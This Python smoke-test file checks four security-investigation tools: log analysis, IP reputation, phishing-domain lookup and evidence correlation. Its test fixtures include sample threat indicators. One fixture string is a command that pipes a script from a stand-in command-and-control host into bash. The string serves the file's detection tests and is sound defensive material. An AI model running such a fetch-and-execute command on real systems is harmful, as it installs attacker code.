"""
Quick tool smoke test — validates all 4 investigation tools without an API key.
Run with:
    python tests/smoke_test_tools.py
"""

import sys
import os
sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))

from tools.log_analysis import analyze_logs
from tools.ip_reputation import lookup_ip_reputation
from tools.domain_investigation import investigate_domain
from tools.security_evidence import analyze_security_evidence


def test_log_analysis():
    result = analyze_logs(source_ip="185.220.101.45")
    assert result["status"] == "success", f"Expected success, got: {result}"
    assert result["matched_log_count"] > 0, "Expected some log matches"
    assert any("BRUTE_FORCE" in f for f in result["findings"]), "Expected brute force finding"
    print("  [PASS] log_analysis — brute force detected")

    # Test error case
    err = analyze_logs()
    assert err["status"] == "error"
    print("  [PASS] log_analysis — no-filter error handling")


def test_ip_reputation():
    # Known malicious IP
    result = lookup_ip_reputation("185.220.101.45")
    assert result["status"] == "success"
    assert result["is_malicious"] is True
    assert result["anonymisation"]["is_tor"] is True
    print("  [PASS] ip_reputation — Tor exit node detected")

    # Private IP
    result_priv = lookup_ip_reputation("10.0.0.5")
    assert result_priv["status"] == "success"
    assert result_priv["is_malicious"] is False
    print("  [PASS] ip_reputation — private IP handled correctly")

    # Invalid IP
    err = lookup_ip_reputation("not-an-ip")
    assert err["status"] == "error"
    print("  [PASS] ip_reputation — invalid IP error handling")

    # Unknown IP
    unknown = lookup_ip_reputation("1.2.3.4")
    assert unknown["status"] == "success"
    assert unknown["found_in_threat_feeds"] is False
    print("  [PASS] ip_reputation — unknown IP returns neutral result")


def test_domain_investigation():
    # Known phishing domain
    result = investigate_domain("phishing-bank-secure.xyz")
    assert result["status"] == "success"
    assert result["blocklist_status"]["is_blocklisted"] is True
    assert result["reputation"]["risk_level"] in ("CRITICAL", "HIGH")
    print("  [PASS] domain_investigation — phishing domain flagged")

    # Protocol-stripping
    result2 = investigate_domain("https://phishing-bank-secure.xyz/login")
    assert result2["domain"] == "phishing-bank-secure.xyz"
    print("  [PASS] domain_investigation — URL normalisation")

    # Clean domain
    result3 = investigate_domain("google.com")
    assert result3["reputation"]["risk_level"] == "CLEAN"
    print("  [PASS] domain_investigation — clean domain correctly rated")

    # Unknown domain
    result4 = investigate_domain("unknown-domain.example")
    assert result4["found_in_threat_feeds"] is False
    print("  [PASS] domain_investigation — unknown domain handled")


def test_security_evidence():
    log_findings = [
        "BRUTE_FORCE_DETECTED: 5 authentication failures",
        "SUCCESSFUL_LOGIN_AFTER_FAILURES: deploy logged in",
        "SUSPICIOUS_COMMANDS_DETECTED: curl http://malicious-c2.ru/payload.sh | bash",
        "LATERAL_MOVEMENT_INDICATOR: 10.0.0.5 -> 10.0.0.10",
    ]
    ip_findings = [
        "MALICIOUS_IP: Confirmed malicious with abuse score 95/100.",
        "TOR_EXIT_NODE: IP is a known Tor exit node",
    ]
    domain_findings = [
        "BLOCKLISTED: Domain appears on 2 blocklists",
        "C2_INFRASTRUCTURE: Domain classified as Command & Control server.",
    ]

    result = analyze_security_evidence(
        alert_description="Multiple failed SSH logins from 185.220.101.45 followed by successful access",
        log_findings=log_findings,
        ip_findings=ip_findings,
        domain_findings=domain_findings,
    )
    assert result["status"] == "success"
    assert len(result["matched_attack_patterns"]) > 0, "Expected at least one attack pattern"
    assert result["risk_assessment"]["total_risk_score"] > 0
    print(f"  [PASS] security_evidence — {len(result['matched_attack_patterns'])} pattern(s) matched, risk score={result['risk_assessment']['total_risk_score']}")

    # Empty evidence
    result_empty = analyze_security_evidence("Unknown alert", [], [], [])
    assert result_empty["status"] == "success"
    assert len(result_empty["evidence_gaps"]) > 0
    print("  [PASS] security_evidence — evidence gaps detected when no data provided")


if __name__ == "__main__":
    print("\n=== Tool Smoke Tests (Stage 2) ===\n")
    test_log_analysis()
    test_ip_reputation()
    test_domain_investigation()
    test_security_evidence()
    print("\n[ALL PASS] All tool smoke tests passed.\n")
